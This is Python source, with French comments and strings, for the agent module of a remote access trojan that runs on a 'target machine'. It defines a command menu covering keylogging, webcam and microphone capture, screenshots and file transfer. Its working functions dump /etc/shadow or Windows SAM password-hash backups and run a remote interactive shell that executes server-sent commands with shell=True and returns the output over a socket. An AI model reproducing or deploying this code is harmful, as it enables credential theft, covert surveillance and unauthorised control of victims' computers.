import os
import platform
import socket
import subprocess
import psutil
from pathlib import Path
from common.config import FORMAT
from common.protocol import TYPE_ERROR, TYPE_FILE, TYPE_TEXT, recv_message, send_message


AGENT_COMMANDS: dict[str, str] = {
    "help": "Affiche la liste des commandes disponibles.",
    "shutdown": "Déconnecte et éteins l'agent",
    "download <chemin>": "Récupère un fichier de la machine cible vers le serveur.",
    "upload <src> <dst>": "Envoie un fichier du serveur vers la machine cible.",
    "shell": "Ouvre un shell interactif (bash sur Linux, cmd sur Windows).",
    "ipconfig": "Affiche la configuration réseau de la machine cible.",
    "screenshot": "Prend une capture d'écran de la machine cible.",
    "search <nom>": "Recherche un fichier sur la machine cible.",
    "hashdump": "Récupère la base SAM (Windows) ou le fichier shadow (Linux).",
    "keylogger <start/stop/dump>": "Enregistre les frappes clavier de la machine cible.",
    "webcam_snapshot": "Prend une photo à l'aide de la webcam.",
    "webcam_stream": "Diffuse en direct le flux vidéo de la webcam.",
    "record_audio <sec>": "Enregistre l'audio à l'aide du microphone.",
}


def get_network_config() -> str:
    """Retourne toutes les interfaces réseau et leurs adresses (Windows & Linux)."""
    lines = []
    for interface, addrs in psutil.net_if_addrs().items():
        lines.append(f"[{interface}]")
        for addr in addrs:
            lines.append(f"  - {addr.family.name} : {addr.address}")
    return "\n".join(lines)


def get_agent_help() -> str:
    """Retourne le texte d'aide formaté des commandes de l'agent."""
    lines = ["=== Commandes disponibles (Agent) ==="]
    for command, description in AGENT_COMMANDS.items():
        lines.append(f"  {command:<20} : {description}")
    return "\n".join(lines)

def search_file(nom: str) -> str:
    """Recherche un fichier dans le dossier utilisateur."""
    resultats = []
    for dossier, _, fichiers in os.walk(Path.home()):
        for f in fichiers:
            if nom.lower() in f.lower():
                resultats.append(str(Path(dossier) / f))
                if len(resultats) >= 50:
                    return "\n".join(resultats)
    if not resultats:
        return f"Aucun fichier trouvé pour '{nom}'"
    return "\n".join(resultats)


def hashdump() -> tuple[str, bytes]:
    """Récupère /etc/shadow (Linux) ou une sauvegarde SAM (Windows)."""
    if platform.system() == "Linux":
        try:
            contenu = Path("/etc/shadow").read_text(encoding=FORMAT, errors="replace")
            return TYPE_TEXT, contenu.encode(FORMAT)
        except PermissionError:
            passwd = Path("/etc/passwd").read_text(encoding=FORMAT, errors="replace")
            return TYPE_TEXT, f"Accès refusé à /etc/shadow.\n\n{passwd}".encode(FORMAT)

    if platform.system() == "Windows":
        for chemin in (r"C:\Windows\System32\config\RegBack\SAM", r"C:\Windows\Repair\SAM"):
            fichier = Path(chemin)
            if fichier.is_file():
                try:
                    return f"{TYPE_FILE}:download/SAM_backup", fichier.read_bytes()
                except PermissionError:
                    continue
        return TYPE_ERROR, "Base SAM inaccessible sans droits Administrateur.".encode(FORMAT)

    return TYPE_ERROR, "OS non supporté.".encode(FORMAT)


def run_shell(connection: socket.socket) -> None:
    """Ouvre un shell interactif (cmd sur Windows, bash sur Linux)."""
    cwd = Path.cwd()
    encoding = "cp850" if platform.system() == "Windows" else "utf-8"
    send_message(
        connection,
        TYPE_TEXT,
        f"Shell ouvert dans {cwd} (exit_shell pour quitter)".encode(FORMAT),
    )

    while True:
        type_msg, data_msg = recv_message(connection)
        if type_msg != TYPE_TEXT:
            continue

        commande = data_msg.decode(FORMAT).strip()
        if commande == "exit_shell":
            send_message(connection, TYPE_TEXT, "Shell fermé.".encode(FORMAT))
            break

        if commande.startswith("cd "):
            dossier = (cwd / commande[3:].strip()).resolve()
            if dossier.is_dir():
                cwd = dossier
                send_message(connection, TYPE_TEXT, f"Dossier courant : {cwd}".encode(FORMAT))
            else:
                send_message(connection, TYPE_ERROR, f"Dossier introuvable : {dossier}".encode(FORMAT))
            continue

        try:
            res = subprocess.run(
                commande,
                shell=True,
                cwd=cwd,
                capture_output=True,
                text=True,
                encoding=encoding,
                errors="replace",
                timeout=30,
            )
            sortie = (res.stdout + res.stderr).strip() or "(aucune sortie)"
            send_message(connection, TYPE_TEXT, sortie.encode(FORMAT))
        except Exception as err:
            send_message(connection, TYPE_ERROR, f"Erreur : {err}".encode(FORMAT))

